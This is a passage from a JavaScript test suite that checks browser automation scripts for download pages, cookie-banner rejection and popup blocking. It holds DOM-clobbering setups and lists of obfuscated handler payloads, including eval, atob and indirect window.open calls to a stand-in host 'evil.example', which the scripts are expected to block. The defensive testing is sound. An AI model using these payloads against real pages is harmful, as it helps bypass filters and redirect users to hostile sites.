      assert.strictEqual(res.state, 'human_gate', `${scriptName} Light DOM childNodes walker must detect human_gate (res=${JSON.stringify(res)})`);
      assert.strictEqual(env.clicks.length, 0);
    }

    // 1b. Open ShadowRoot walker path (collectRootText / _hpCollectRootText always walk childNodes)
    {
      const env = createClobberableWebIdlEnv();
      const host = env.h('div', { id: 'shadow-gate' });
      const sr = host.attachShadow();
      const clobberChildNodes = env.h('img', { name: 'childNodes', src: '/p.png' });
      const clobberTextContent = env.h('img', { name: 'textContent', src: '/p.png' });
      const textNode = { nodeType: 3, nodeValue: 'Verify you are human', parentNode: null, parentElement: null, ownerDocument: env.doc };
      const form = env.h('form', {}, [clobberChildNodes, clobberTextContent]);
      textNode.parentNode = form;
      textNode.parentElement = form;
      form.childNodes = [clobberChildNodes, clobberTextContent, textNode];
      sr.appendChild(form);
      const btn = env.h('a', btnAttrs, btnText);
      env.body.appendChild(host);
      env.body.appendChild(btn);
      env.finalize();
      clobberProp(form, 'childNodes', clobberChildNodes);
      clobberProp(form, 'children', clobberChildNodes);
      clobberProp(form, 'textContent', clobberTextContent);

      const res = JSON.parse(vm.runInContext(script, vm.createContext(env.win)));
      assert.strictEqual(res.state, 'human_gate', `${scriptName} ShadowRoot childNodes walker must detect human_gate (res=${JSON.stringify(res)})`);
      assert.strictEqual(env.clicks.length, 0);
    }
  }
});

test('Pass 17 Finding 1: <form name="documentElement"> + <img name="elementFromPoint"> cannot break anti_overlay_guard::markPopupBlocked or flow_assistant_probe::deepElementFromPoint', () => {
  // 1. anti_overlay_guard.js: markPopupBlocked stamps real <html> despite document.documentElement clobber
  {
    const env = createClobberableWebIdlEnv();
    const realHtml = env.doc.documentElement;
    const clobberSetAttr = env.h('img', { name: 'setAttribute', src: '/p.png' });
    const clobberDocEl = env.h('form', { name: 'documentElement' }, [clobberSetAttr]);
    env.body.appendChild(clobberDocEl);
    env.win.open = () => ({ opened: true });
    env.finalize();
    clobberProp(env.doc, 'documentElement', clobberDocEl);
    clobberProp(clobberDocEl, 'setAttribute', clobberSetAttr);

    const ctx = vm.createContext(env.win);
    vm.runInContext(SCRIPTS.guard, ctx);
    const popupRes = vm.runInContext(`window.open('https://popads.net/pop')`, ctx);
    assert.strictEqual(popupRes, null, 'ad popup must be blocked');
    assert(
      Number(realHtml.attrs['data-aether-popup-blocked-at']) > 0,
      'markPopupBlocked must stamp real <html> via _safeDocElement + _safeSetAttr'
    );
    assert.strictEqual(
      clobberDocEl.attrs['data-aether-popup-blocked-at'],
      undefined,
      'markPopupBlocked must not stamp clobbered <form name="documentElement">'
    );
  }

  // 2. flow_assistant_probe.js: deepElementFromPoint + CDP click + popup retry stamp survive documentElement/elementFromPoint clobber
  {
    const env = createClobberableWebIdlEnv();
    env.win.__aetherCdpTrustedClick = true;
    const realHtml = env.doc.documentElement;
    const clobberDocEl = env.h('form', { name: 'documentElement' });
    const clobberEfp = env.h('img', { name: 'elementFromPoint', src: '/p.png' });
    const shadowHost = env.h('div', { id: 'dl-host' });
    const sr = shadowHost.attachShadow();
    const btn = env.h('a', { href: '/download/file.zip', class: 'download-btn' }, 'Free Download');
    sr.appendChild(btn);
    env.doc.elementFromPoint = () => shadowHost;
    sr.elementFromPoint = () => btn;
    env.body.appendChild(clobberDocEl);
    env.body.appendChild(clobberEfp);
    env.body.appendChild(shadowHost);
    env.finalize();
    // Simulate popup-blocked retry timestamp via trusted Isolated-World window property while documentElement & elementFromPoint are clobbered
    env.win.__aetherPopupBlockedAt = Date.now();
    btn.attrs['data-aether-clicked'] = '1';
    btn.attrs['data-aether-click-count'] = '1';
    btn.attrs['data-aether-total-clicks'] = '1';
    btn.attrs['data-aether-clicked-sig'] = 'free download|href=/download/file.zip||';
    btn.attrs['data-aether-clicked-at'] = String(Date.now() - 500);

    clobberProp(env.doc, 'documentElement', clobberDocEl);
    clobberProp(env.doc, 'elementFromPoint', clobberEfp);

    const res = JSON.parse(vm.runInContext(SCRIPTS.flow, vm.createContext(env.win)));
    assert.strictEqual(res.state, 'cdp_click', `deepElementFromPoint + popup retry must succeed despite documentElement/elementFromPoint clobber (res=${JSON.stringify(res)})`);
    assert(typeof res.x === 'number' && typeof res.y === 'number');
  }
});

test('Pass 17 Finding 2: 31 <form><img name="shadowRoot"></form> elements cannot exhaust 32-root cap before real open ShadowRoot containing .cf-turnstile', () => {
  for (const useWebIdl of [true, false]) {
    for (const [scriptName, script, btnAttrs, btnText] of [
      ['flow_assistant_probe', SCRIPTS.flow, { href: '/download/file.zip', class: 'download-btn' }, 'Free Download'],
      ['hidden_probe', SCRIPTS.hidden, { id: 'download-btn', href: '/download/file.zip' }, 'Download'],
    ]) {
      const env = useWebIdl ? createClobberableWebIdlEnv() : createMockEnv();
      const decoyForms = [];
      for (let i = 0; i < 31; i++) {
        const fakeSrImg = env.h('img', { name: 'shadowRoot', src: `/decoy-${i}.png` });
        const form = env.h('form', { id: `decoy-${i}` }, [fakeSrImg]);
        env.body.appendChild(form);
        decoyForms.push([form, fakeSrImg]);
      }
      const realHost = env.h('div', { id: 'real-turnstile-host' });
      const realSr = realHost.attachShadow();
      realSr.appendChild(env.h('div', { class: 'cf-turnstile' }));
      const btn = env.h('a', btnAttrs, btnText);
      env.body.appendChild(realHost);
      env.body.appendChild(btn);
      if (useWebIdl) env.finalize();
      // Clobber .shadowRoot on all 31 <form> elements with their <img name="shadowRoot"> (nodeType === 1)
      for (const [form, fakeSrImg] of decoyForms) {
        clobberProp(form, 'shadowRoot', fakeSrImg);
      }

      const res = JSON.parse(vm.runInContext(script, vm.createContext(env.win)));
      assert.strictEqual(
        res.state,
        'human_gate',
        `${scriptName} (webIdl=${useWebIdl}) must skip fake <img name="shadowRoot"> and detect real ShadowRoot .cf-turnstile (res=${JSON.stringify(res)})`
      );
      assert.strictEqual(env.clicks.length, 0);
    }
  }
});

test('Pass 17 Finding 3: clobbered <form role="button"> with banned label ("High-Speed Premium VPN Upgrade — Report Abuse") is rejected', () => {
  // Attack: <form role="button" data-download-url="/download/file.zip">High-Speed Premium VPN Upgrade — Report Abuse<img name="innerText"></form>
  {
    const env = createClobberableWebIdlEnv();
    const clobberInnerText = env.h('img', { name: 'innerText', src: '/p.png' });
    const clobberTextContent = env.h('img', { name: 'textContent', src: '/p.png' });
    const clobberDisabled = env.h('img', { name: 'disabled', src: '/p.png' });
    const form = env.h(
      'form',
      { role: 'button', 'data-download-url': '/download/file.zip', class: 'download-btn' },
      ['High-Speed Premium VPN Upgrade — Report Abuse', clobberInnerText, clobberTextContent, clobberDisabled]
    );
    env.body.appendChild(form);
    env.finalize();
    clobberProp(form, 'innerText', clobberInnerText);
    clobberProp(form, 'textContent', clobberTextContent);
    clobberProp(form, 'disabled', clobberDisabled);

    const res = JSON.parse(vm.runInContext(SCRIPTS.flow, vm.createContext(env.win)));
    assert.strictEqual(env.clicks.length, 0, `flow_assistant_probe must reject clobbered banned <form role="button"> (res=${JSON.stringify(res)})`);
  }

  // Also test hidden_probe.js: banned text on clobbered ancestor <form role="button"> wrapping a download button
  {
    const env = createClobberableWebIdlEnv();
    const clobberInnerText = env.h('img', { name: 'innerText', src: '/p.png' });
    const clobberTextContent = env.h('img', { name: 'textContent', src: '/p.png' });
    const form = env.h(
      'form',
      { role: 'button' },
      ['High-Speed Premium VPN Upgrade', clobberInnerText, clobberTextContent, env.h('a', { id: 'download-btn', href: '/download/file.zip' }, 'Download')]
    );
    env.body.appendChild(form);
    env.finalize();
    clobberProp(form, 'innerText', clobberInnerText);
    clobberProp(form, 'textContent', clobberTextContent);

    const res = JSON.parse(vm.runInContext(SCRIPTS.hidden, vm.createContext(env.win)));
    assert.strictEqual(env.clicks.length, 0, `hidden_probe must reject banned clobbered <form> text (res=${JSON.stringify(res)})`);
  }

  // Positive control: benign <form role="button" data-download-url="/download/file.zip">Free Download</form>
  // with innerText/click/setAttribute/getAttribute/disabled clobbered MUST still click without throwing TypeError
  {
    const env = createClobberableWebIdlEnv();
    const clobberInner = env.h('img', { name: 'innerText', src: '/p.png' });
    const clobberClick = env.h('img', { name: 'click', src: '/p.png' });
    const clobberSetAttr = env.h('img', { name: 'setAttribute', src: '/p.png' });
    const clobberGetAttr = env.h('img', { name: 'getAttribute', src: '/p.png' });
    const clobberDisabled = env.h('img', { name: 'disabled', src: '/p.png' });
    const form = env.h(
      'form',
      { role: 'button', 'data-download-url': '/download/file.zip', class: 'download-btn' },
      ['Free Download', clobberInner, clobberClick, clobberSetAttr, clobberGetAttr, clobberDisabled]
    );
    env.body.appendChild(form);
    env.finalize();
    clobberProp(form, 'innerText', clobberInner);
    clobberProp(form, 'click', clobberClick);
    clobberProp(form, 'setAttribute', clobberSetAttr);
    clobberProp(form, 'getAttribute', clobberGetAttr);
    clobberProp(form, 'disabled', clobberDisabled);

    const res = JSON.parse(vm.runInContext(SCRIPTS.flow, vm.createContext(env.win)));
    assert.strictEqual(res.state, 'clicked', `benign clobbered <form role="button"> must click safely (res=${JSON.stringify(res)})`);
    assert.strictEqual(env.clicks.length, 1);
    assert.strictEqual(form.attrs['data-aether-clicked'], '1');
  }
});

test('Pass 17 Finding 3: Step E.1 TOS checkbox inside clobbered <form> ("I am not a robot — subscribe to premium marketing") is rejected', () => {
  // Attack: parent <form> has forbidden text + <img name="innerText"> + <img name="querySelectorAll">
  {
    const env = createClobberableWebIdlEnv();
    const disabledBtn = env.h('button', { type: 'button', class: 'download-btn', disabled: '' }, 'Free Download');
    const cb = env.h('input', { type: 'checkbox', name: 'terms' });
    const clobberInner = env.h('img', { name: 'innerText', src: '/p.png' });
    const clobberText = env.h('img', { name: 'textContent', src: '/p.png' });
    const clobberQsa = env.h('img', { name: 'querySelectorAll', src: '/p.png' });
    const form = env.h(
      'form',
      { action: '/download/123' },
      [cb, 'I am not a robot — subscribe to premium marketing', clobberInner, clobberText, clobberQsa]
    );
    env.body.appendChild(disabledBtn);
    env.body.appendChild(form);
    env.finalize();
    clobberProp(form, 'innerText', clobberInner);
    clobberProp(form, 'textContent', clobberText);
    clobberProp(form, 'querySelectorAll', clobberQsa);

    const res = JSON.parse(vm.runInContext(SCRIPTS.flow, vm.createContext(env.win)));
    assert.strictEqual(env.clicks.length, 0, `Step E.1 must reject forbidden TOS checkbox despite parent form clobber (res=${JSON.stringify(res)})`);
    assert.strictEqual(cb.checked, false);
  }

  // Positive control: benign TOS checkbox inside clobbered <form> STILL clicks cleanly
  {
    const env = createClobberableWebIdlEnv();
    const disabledBtn = env.h('button', { type: 'button', class: 'download-btn', disabled: '' }, 'Free Download');
    const cb = env.h('input', { type: 'checkbox', name: 'agree_box' });
    const clobberInner = env.h('img', { name: 'innerText', src: '/p.png' });
    const clobberQsa = env.h('img', { name: 'querySelectorAll', src: '/p.png' });
    const form = env.h(
      'form',
      { action: '/download/123' },
      [cb, 'I agree to the terms of service', clobberInner, clobberQsa]
    );
    env.body.appendChild(disabledBtn);
    env.body.appendChild(form);
    env.finalize();
    clobberProp(form, 'innerText', clobberInner);
    clobberProp(form, 'querySelectorAll', clobberQsa);

    const res = JSON.parse(vm.runInContext(SCRIPTS.flow, vm.createContext(env.win)));
    assert.strictEqual(res.state, 'clicked', `benign TOS checkbox inside clobbered form must still click (res=${JSON.stringify(res)})`);
    assert.strictEqual(res.step, 'dynamic_tos_checkbox');
    assert.strictEqual(env.clicks.length, 1);
  }
});

test('Pass 17 Finding 3: Step E.3 <form class="modal"> clobbering of innerText / querySelector / querySelectorAll cannot bypass consent/auth guards or throw TypeError', () => {
  // 1. Cookie consent & sign-in modal with clobbered innerText/textContent/className -> MUST NOT click "Continue"
  {
    const env = createClobberableWebIdlEnv();
    const clobberInner = env.h('img', { name: 'innerText', src: '/p.png' });
    const clobberText = env.h('img', { name: 'textContent', src: '/p.png' });
    const clobberCls = env.h('img', { name: 'className', src: '/p.png' });
    const clobberId = env.h('img', { name: 'id', src: '/p.png' });
    const continueBtn = env.h('button', { type: 'button' }, 'Continue');
    const form = env.h(
      'form',
      { class: 'modal', action: '/consent' },
      ['Cookie consent & privacy policy — Sign in', clobberInner, clobberText, clobberCls, clobberId, continueBtn]
    );
    env.body.appendChild(form);
    env.finalize();
    clobberProp(form, 'innerText', clobberInner);
    clobberProp(form, 'textContent', clobberText);
    clobberProp(form, 'className', clobberCls);
    clobberProp(form, 'id', clobberId);

    const res = JSON.parse(vm.runInContext(SCRIPTS.flow, vm.createContext(env.win)));
    assert.strictEqual(env.clicks.length, 0, `Step E.3 must reject clobbered consent/sign-in modal (res=${JSON.stringify(res)})`);
  }

  // 2. <form class="modal">Modal<img name="querySelector"><button type="button">Close</button></form> -> MUST NOT throw TypeError
  {
    const env = createClobberableWebIdlEnv();
    const clobberQs = env.h('img', { name: 'querySelector', src: '/p.png' });
    const clobberQsa = env.h('img', { name: 'querySelectorAll', src: '/p.png' });
    const closeBtn = env.h('button', { type: 'button' }, 'Close');
    const form = env.h('form', { class: 'modal' }, ['Modal', clobberQs, clobberQsa, closeBtn]);
    env.body.appendChild(form);
    env.finalize();
    clobberProp(form, 'querySelector', clobberQs);
    clobberProp(form, 'querySelectorAll', clobberQsa);

    const res = JSON.parse(vm.runInContext(SCRIPTS.flow, vm.createContext(env.win)));
    assert.strictEqual(res.state, 'clicked', `benign modal with clobbered querySelector must not throw and should dismiss cleanly (res=${JSON.stringify(res)})`);
    assert.strictEqual(res.step, 'dynamic_dismiss_modal');
    assert.strictEqual(env.clicks.length, 1);
  }

  // 3. <form class="modal"> with <img name="querySelector"> AND <input type="email"> -> _safeQs MUST still see input[type="email"] and refuse to dismiss
  {
    const env = createClobberableWebIdlEnv();
    const clobberQs = env.h('img', { name: 'querySelector', src: '/p.png' });
    const clobberQsa = env.h('img', { name: 'querySelectorAll', src: '/p.png' });
    const emailInp = env.h('input', { type: 'email', name: 'email' });
    const closeBtn = env.h('button', { type: 'button' }, 'Close');
    const form = env.h('form', { class: 'modal' }, ['Notice', clobberQs, clobberQsa, emailInp, closeBtn]);
    env.body.appendChild(form);
    env.finalize();
    clobberProp(form, 'querySelector', clobberQs);
    clobberProp(form, 'querySelectorAll', clobberQsa);

    const res = JSON.parse(vm.runInContext(SCRIPTS.flow, vm.createContext(env.win)));
    assert.strictEqual(env.clicks.length, 0, `Step E.3 _safeQs must detect input[type="email"] despite querySelector clobber (res=${JSON.stringify(res)})`);
  }
});

test('Deep QC M-6: hidden Step-2 Turnstile does NOT disable anti_overlay_guard or cmp_auto_reject, while visible Turnstile halts both', () => {
  // 1. Hidden Step-2 Turnstile (display:none & [hidden]) must NOT disable anti_overlay_guard overlay neutralization
  for (const hiddenAttrs of [
    { class: 'cf-turnstile', style: 'display: none' },
    { class: 'cf-turnstile', hidden: '' },
  ]) {
    const env = createClobberableWebIdlEnv();
    const hiddenGate = env.h('div', hiddenAttrs);
    const overlay = env.h('div', { class: 'ad-shield' });
    overlay.getBoundingClientRect = () => ({ left: 0, top: 0, right: 1280, bottom: 800, width: 1280, height: 800 });
    env.win.getComputedStyle = (el) => {
      if (el === overlay) {
        return { position: 'fixed', pointerEvents: 'auto', display: 'block', visibility: 'visible', zIndex: '99999', opacity: '0', backgroundColor: 'transparent' };
      }
      if (el === hiddenGate && hiddenAttrs.style) {
        return { position: 'static', pointerEvents: 'auto', display: 'none', visibility: 'visible', zIndex: 'auto', opacity: '1', backgroundColor: 'transparent' };
      }
      return { position: 'static', pointerEvents: 'auto', display: 'block', visibility: 'visible', zIndex: 'auto', opacity: '1', backgroundColor: 'rgb(255,255,255)' };
    };
    env.body.appendChild(hiddenGate);
    env.body.appendChild(overlay);
    env.finalize();
    // Also verify clobbered overlay.getBoundingClientRect cannot break anti_overlay_guard
    clobberProp(overlay, 'getBoundingClientRect', env.h('img', { name: 'getBoundingClientRect' }));

    vm.runInContext(SCRIPTS.guard, vm.createContext(env.win));
    assert.strictEqual(
      overlay.getAttribute('data-aether-overlay-neutralized'),
      '1',
      `hidden Step-2 Turnstile (${JSON.stringify(hiddenAttrs)}) must not disable Step-1 overlay neutralization`
    );
  }

  // 2. Hidden Step-2 Turnstile must NOT disable cmp_auto_reject.js CMP rejection
  {
    const env = createClobberableWebIdlEnv();
    const hiddenWrapper = env.h('div', { style: 'display: none' }, [
      env.h('div', { class: 'cf-turnstile' }),
    ]);
    const rejectBtn = env.h('button', { type: 'button' }, 'Reject all');
    env.body.appendChild(hiddenWrapper);
    env.body.appendChild(rejectBtn);
    env.finalize();

    vm.runInContext(SCRIPTS.cmp, vm.createContext(env.win));
    assert.strictEqual(env.clicks.length, 1, 'hidden Step-2 Turnstile must not disable CMP Reject all click');
  }

  // 3. Visible Turnstile STILL halts cmp_auto_reject.js
  {
    const env = createClobberableWebIdlEnv();
    const visibleGate = env.h('div', { class: 'cf-turnstile' });
    const rejectBtn = env.h('button', { type: 'button' }, 'Reject all');
    env.body.appendChild(visibleGate);
    env.body.appendChild(rejectBtn);
    env.finalize();

    vm.runInContext(SCRIPTS.cmp, vm.createContext(env.win));
    assert.strictEqual(env.clicks.length, 0, 'visible Turnstile must still halt CMP auto-reject');
  }
});

test('Deep QC M-6: attacker-writable data-aether-popup-blocked-at DOM attribute cannot bypass flow_assistant_probe click cooldown', () => {
  const env = createClobberableWebIdlEnv();
  env.win.__aetherCdpTrustedClick = true;
  const realHtml = env.doc.documentElement;
  const btn = env.h('a', { href: '/download/file.zip', class: 'download-btn' }, 'Free Download');
  env.body.appendChild(btn);
  env.finalize();

  // Attacker writes data-aether-popup-blocked-at directly to <html> while Isolated World __aetherPopupBlockedAt is 0
  realHtml.attrs['data-aether-popup-blocked-at'] = String(Date.now());
  btn.attrs['data-aether-clicked'] = '1';
  btn.attrs['data-aether-click-count'] = '1';
  btn.attrs['data-aether-total-clicks'] = '1';
  btn.attrs['data-aether-clicked-sig'] = 'free download|href=/download/file.zip||';
  btn.attrs['data-aether-clicked-at'] = String(Date.now() - 500);

  const res = JSON.parse(vm.runInContext(SCRIPTS.flow, vm.createContext(env.win)));
  assert.notStrictEqual(
    res.state,
    'cdp_click',
    `untrusted DOM attribute data-aether-popup-blocked-at must not bypass click cooldown (res=${JSON.stringify(res)})`
  );
  assert.strictEqual(env.clicks.length, 0);
});

test('Pass 2B: inline JS obfuscation blocks member/optional-chain/bracket eval/atob/Function/fromCharCode/fromCodePoint across all 3 scripts', () => {
  const payloads = [
    "window.eval('location.href=\"https://evil.example\"')",
    "globalThis?.Function('return 1')()",
    "window.atob('aHR0cHM6Ly9ldmlsLmV4YW1wbGU=')",
    "String.fromCharCode(104,116,116,112)",
    "String.fromCodePoint(104,116,116,112)",
    "window['eval']('1')",
    "String['fromCharCode'](65)",
    "(0, eval)('1')",
    "window.eval.call(window, '1')",
  ];

  for (const payload of payloads) {
    // 1. flow_assistant_probe.js
    {
      const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
        body.appendChild(h('button', { type: 'button', class: 'download-btn', onclick: payload }, 'Free Download'));
      });
      assert.strictEqual(clicks.length, 0, `flow_assistant_probe must block inline obfuscation: ${payload} (got ${JSON.stringify(result)})`);
      assert.notStrictEqual(result.state, 'clicked');
    }
    // 2. hidden_probe.js
    {
      const { result, clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
        body.appendChild(h('button', { id: 'download-btn', type: 'button', onclick: payload }, 'Download'));
      });
      assert.strictEqual(clicks.length, 0, `hidden_probe must block inline obfuscation: ${payload}`);
      assert.strictEqual(result.state, 'no_button');
    }
    // 3. cmp_auto_reject.js
    {
      const { clicks } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
        body.appendChild(h('button', { type: 'button', onclick: payload }, 'Reject All'));
      });
      assert.strictEqual(clicks.length, 0, `cmp_auto_reject must block inline obfuscation: ${payload}`);
    }
  }

  // Positive control: benign non-obfuscated handler names containing substrings like `myEval()` remain allowed
  {
    const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
      body.appendChild(h('button', { type: 'button', class: 'download-btn', onclick: 'myEval(); startDownload()' }, 'Free Download'));
    });
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }
});

test('Pass 2B: domain_gate_prelude pinned single-TLD filehosts reject cross-TLD impostors', () => {
  const pinnedCases = [
    ['https://mediafire.com/file/abc', 'https://mediafire.org/landing/step2'],
    ['https://fileq.net/abc', 'https://fileq.com/landing/step2'],
    ['https://pixeldrain.com/u/abc', 'https://pixeldrain.org/landing/step2'],
    ['https://gofile.io/d/abc', 'https://gofile.com/landing/step2'],
    ['https://1fichier.com/?abc', 'https://1fichier.net/landing/step2'],
    ['https://qiwi.gg/file/abc', 'https://qiwi.com/landing/step2'],
  ];

  for (const [pageUrl, evilHref] of pinnedCases) {
    const { result, clicks } = runProbe(
      SCRIPTS.flow,
      ({ body, h }) => {
        body.appendChild(h('a', { href: evilHref, class: 'download-btn' }, 'Free Download'));
      },
      pageUrl
    );
    assert.strictEqual(
      clicks.length,
      0,
      `pinned single-TLD host ${pageUrl} must NOT allow cross-TLD link ${evilHref} (res=${JSON.stringify(result)})`
    );
    assert.notStrictEqual(result.state, 'clicked');

    const cmpRun = runProbe(
      SCRIPTS.cmp,
      ({ body, h }) => {
        body.appendChild(h('a', { href: evilHref }, 'Reject All'));
      },
      pageUrl
    );
    assert.strictEqual(
      cmpRun.clicks.length,
      0,
      `cmp_auto_reject on ${pageUrl} must NOT allow cross-TLD link ${evilHref}`
    );
  }

  // Same-host subdomain remains allowed
  {
    const { result, clicks } = runProbe(
      SCRIPTS.flow,
      ({ body, h }) => {
        body.appendChild(h('a', { href: 'https://download2264.mediafire.com/file.zip', class: 'download-btn' }, 'Free Download'));
      },
      'https://www.mediafire.com/file/abc'
    );
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }
});

test('v3.2.2: openObfuscatedRe blocks indirect open.call/apply/bind, (0,open), and arbitrary-receiver bracket open in flow & hidden probes', () => {
  const payloads = [
    "open.call(window, 'https://evil.example/ad')",
    "window.open.call(window, targetUrl)",
    "open.apply(window, ['https://evil.example/ad'])",
    "open.bind(window)('https://evil.example/ad')",
    "(open)('https://evil.example/ad')",
    "(0, open)('https://evil.example/ad')",
    "window['open'].call(window, 'https://evil.example/ad')",
    "this['open']('https://evil.example/ad')",
    "frames['open']('https://evil.example/ad')",
    "myObj['open'](targetUrl)",
  ];

  for (const payload of payloads) {
    {
      const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
        body.appendChild(h('button', { type: 'button', class: 'download-btn', onclick: payload }, 'Free Download'));
      });
      assert.strictEqual(clicks.length, 0, `flow_assistant_probe must block obfuscated open: ${payload} (res=${JSON.stringify(result)})`);
      assert.notStrictEqual(result.state, 'clicked');
    }
    {
      const { result, clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
        body.appendChild(h('button', { id: 'download-btn', type: 'button', onclick: payload }, 'Download'));
      });
      assert.strictEqual(clicks.length, 0, `hidden_probe must block obfuscated open: ${payload} (res=${JSON.stringify(result)})`);
      assert.strictEqual(result.state, 'no_button');
    }
  }

  // Positive control: direct same-origin window['open']('https://example.com/dl/ok.zip') remains allowed
  {
    const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
      body.appendChild(h('button', { type: 'button', class: 'download-btn', onclick: "window['open']('https://example.com/dl/ok.zip')" }, 'Free Download'));
    });
    assert.strictEqual(result.state, 'clicked', `safe same-origin window['open'] must remain allowed (res=${JSON.stringify(result)})`);
    assert.strictEqual(clicks.length, 1);
  }
  {
    const { result, clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
      body.appendChild(h('button', { id: 'download-btn', type: 'button', onclick: "window['open']('https://example.com/dl/ok.zip')" }, 'Download'));
    });
    assert.strictEqual(result.state, 'clicked', `safe same-origin window['open'] must remain allowed in hidden_probe (res=${JSON.stringify(result)})`);
    assert.strictEqual(clicks.length, 1);
  }
});

test('v3.2.3: optional-chaining calls, parenthesized receiver, frames/defaultView.open, and (0, window.open) are blocked across all 3 scripts', () => {
  const obfPayloads = [
    "eval?.('1')",
    "atob?.('aHR0cHM6Ly9ldmlsLmV4YW1wbGU=')",
    "String.fromCharCode?.(65)",
    "eval.call?.(null, '1')",
  ];
  for (const payload of obfPayloads) {
    {
      const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
        body.appendChild(h('button', { type: 'button', class: 'download-btn', onclick: payload }, 'Free Download'));
      });
      assert.strictEqual(clicks.length, 0, `flow_assistant_probe must block optional-chain obfuscation: ${payload} (res=${JSON.stringify(result)})`);
      assert.notStrictEqual(result.state, 'clicked');
    }
    {
      const { result, clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
        body.appendChild(h('button', { id: 'download-btn', type: 'button', onclick: payload }, 'Download'));
      });
      assert.strictEqual(clicks.length, 0, `hidden_probe must block optional-chain obfuscation: ${payload}`);
      assert.strictEqual(result.state, 'no_button');
    }
    {
      const { clicks } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
        body.appendChild(h('button', { type: 'button', onclick: payload }, 'Reject All'));
      });
      assert.strictEqual(clicks.length, 0, `cmp_auto_reject must block optional-chain obfuscation: ${payload}`);
    }
  }

  const openPayloads = [
    "open?.('https://evil.example/ad')",
    "window.open?.('https://evil.example/ad')",
    "window['open']?.('https://evil.example/ad')",
    "(window)['open']('https://evil.example/ad')",
    "frames.open('https://evil.example/ad')",
    "document.defaultView.open('https://evil.example/ad')",
    "(0, window.open)('https://evil.example/ad')",
  ];
  for (const payload of openPayloads) {
    {
      const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
        body.appendChild(h('button', { type: 'button', class: 'download-btn', onclick: payload }, 'Free Download'));
      });
      assert.strictEqual(clicks.length, 0, `flow_assistant_probe must block open variant: ${payload} (res=${JSON.stringify(result)})`);
      assert.notStrictEqual(result.state, 'clicked');
    }
    {
      const { result, clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
        body.appendChild(h('button', { id: 'download-btn', type: 'button', onclick: payload }, 'Download'));
      });
      assert.strictEqual(clicks.length, 0, `hidden_probe must block open variant: ${payload} (res=${JSON.stringify(result)})`);
      assert.strictEqual(result.state, 'no_button');
    }
    {
      const { clicks } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
        body.appendChild(h('button', { type: 'button', onclick: payload }, 'Reject All'));
      });
      assert.strictEqual(clicks.length, 0, `cmp_auto_reject must block open variant: ${payload}`);
    }
  }

  // Positive controls: benign handlers remain allowed across all 3 scripts
  {
    const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
      body.appendChild(h('button', { type: 'button', class: 'download-btn', onclick: "window.open('https://example.com/ok.zip')" }, 'Free Download'));
    });
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }
  {
    const { result, clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
      body.appendChild(h('button', { id: 'download-btn', type: 'button', onclick: "window.open('https://example.com/ok.zip')" }, 'Download'));
    });
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }
  {
    const { clicks } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
      body.appendChild(h('button', { type: 'button', onclick: 'dismissBanner()' }, 'Reject All'));
    });
    assert.strictEqual(clicks.length, 1);
  }
});

if (process.exitCode) {
  process.exit(process.exitCode);
}
console.log(`ALL ${passed} JS SECURITY BEHAVIORAL TESTS PASSED!`);
